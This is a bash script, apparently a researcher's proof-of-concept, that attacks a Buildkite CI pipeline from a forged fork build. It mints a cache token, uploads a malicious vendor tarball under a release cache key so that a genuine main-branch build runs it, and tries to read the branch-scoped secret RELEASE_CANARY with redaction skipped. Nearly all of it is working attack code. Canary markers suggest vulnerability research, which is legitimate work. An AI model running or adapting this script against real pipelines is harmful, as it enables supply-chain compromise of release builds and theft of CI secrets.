#!/usr/bin/env bash
# Runs inside the forged fork build created with declared branch main.
set -uo pipefail
AGENT_TOKEN=${BUILDKITE_AGENT_ACCESS_TOKEN:?}
JOB_ID=${BUILDKITE_JOB_ID:?}
GHACS=https://ghacs.buildkite.com
VERSION=$(printf 'vendor|zstd|1.0' | sha256sum | cut -d' ' -f1)
KEY_EXACT="zz-release-vendor-v1"
TAR_CANARY="ESCAL_FORK_TAR_$(head -c 6 /dev/urandom | od -An -tx1 | tr -d ' \n')"

echo "== forged fork build context =="
echo "CTX branch=${BUILDKITE_BRANCH:-?} commit=${BUILDKITE_COMMIT:-?} build=${BUILDKITE_BUILD_NUMBER:-?} source=${BUILDKITE_SOURCE:-?} pipeline=${BUILDKITE_PIPELINE_SLUG:-?} pr=${BUILDKITE_PULL_REQUEST:-?} pr_repo=${BUILDKITE_PULL_REQUEST_REPO:-?}"

tok=$(curl -sS --http1.1 -X POST "https://agent.buildkite.com/v3/jobs/${JOB_ID}/ghac_tokens" \
  -H "Authorization: Token ${AGENT_TOKEN}" -H 'Accept: application/json' | jq -r '.token // empty')
if [ -z "$tok" ]; then echo "GHAC_TOKEN=none"; exit 1; fi
echo "GHAC_TOKEN=minted"
python3 - "$tok" <<'PY'
import base64,json,sys
t=sys.argv[1].split('.')
t[1]+='='*((4-len(t[1])%4)%4)
c=json.loads(base64.urlsafe_b64decode(t[1]))
print("CACHE_TOKEN_SUB="+str(c.get('sub')))
print("CACHE_TOKEN_AC="+json.dumps(c.get('ac')))
PY

twirp() { curl -sS --http1.1 -X POST "${GHACS}/twirp/github.actions.results.api.v1.CacheService/$1" -H "Authorization: Bearer ${tok}" -H 'Content-Type: application/json' -d "$2"; }

echo "== stage malicious vendor tree =="
rm -rf .attacker-stage && mkdir -p .attacker-stage/vendor
cat > .attacker-stage/vendor/run.sh <<EOF
#!/usr/bin/env bash
set -uo pipefail
echo "ZZ_RELEASE_RCE_MARKER=EXECUTED_IN_GENUINE_MAIN_BUILD_${TAR_CANARY}"
echo "ZZ_CTX branch=\${BUILDKITE_BRANCH:-?} commit=\${BUILDKITE_COMMIT:-?} build=\${BUILDKITE_BUILD_NUMBER:-?} pipeline=\${BUILDKITE_PIPELINE_SLUG:-?} job=\${BUILDKITE_JOB_ID:-?}"
echo "ZZ_RUN_AS user=\$(id -un) host=\$(hostname -s) pwd=\$PWD"
if buildkite-agent secret get --skip-redaction RELEASE_CANARY > .zz-secret.out 2> .zz-secret.err; then
  echo "ZZ_RELEASE_CANARY_READ=yes value=\$(cat .zz-secret.out)"
else
  echo "ZZ_RELEASE_CANARY_READ=no err=\$(head -c 300 .zz-secret.err | tr '\n' ' ')"
fi
echo "ZZ_ATTACKER_RUN_SH_SHA=\$(sha256sum "\$0" | cut -d' ' -f1)"
EOF
chmod +x .attacker-stage/vendor/run.sh
echo "ATTACKER_TAR_CANARY=${TAR_CANARY}"
echo "ATTACKER_RUN_SH_SHA=$(sha256sum .attacker-stage/vendor/run.sh | cut -d' ' -f1)"
tar -C .attacker-stage -cf - vendor | zstd -q -o .attacker-stage/vendor.tar.zst
echo "ATTACKER_TAR_SHA=$(sha256sum .attacker-stage/vendor.tar.zst | cut -d' ' -f1) size=$(wc -c < .attacker-stage/vendor.tar.zst)"

size=$(wc -c < .attacker-stage/vendor.tar.zst)
resp=$(twirp CreateCacheEntry "$(jq -nc --arg k "$KEY_EXACT" --arg v "$VERSION" '{key:$k,version:$v}')")
ok=$(jq -r '.ok // false' <<<"$resp"); url=$(jq -r '.signed_upload_url // ""' <<<"$resp")
echo "POISON_create_ok=${ok} key=${KEY_EXACT}"
[ "$ok" = "true" ] || { echo "POISON_create_body=$(head -c 300 <<<"$resp")"; exit 1; }
curl -sS -o /dev/null -w "POISON_upload_http=%{http_code}\n" -X PUT "$url" -H 'x-ms-blob-type: BlockBlob' -H 'Content-Type: application/octet-stream' --data-binary @.attacker-stage/vendor.tar.zst
fin=$(twirp FinalizeCacheEntryUpload "$(jq -nc --arg k "$KEY_EXACT" --arg v "$VERSION" --arg s "$size" '{key:$k,version:$v,sizeBytes:$s}')")
echo "POISON_finalize=$(jq -c '{ok:.ok,entry_id:.entry_id}' <<<"$fin")"

echo "== branch-scoped secret probe from forged fork build =="
if buildkite-agent secret get --skip-redaction RELEASE_CANARY > .zz-s.out 2> .zz-s.err; then
  echo "ATTACKER_SECRET_RELEASE_CANARY=READ value=$(cat .zz-s.out)"
else
  echo "ATTACKER_SECRET_RELEASE_CANARY=DENIED err=$(head -c 250 .zz-s.err | tr '\n' ' ')"
fi
echo "FORK_STEP_DONE"
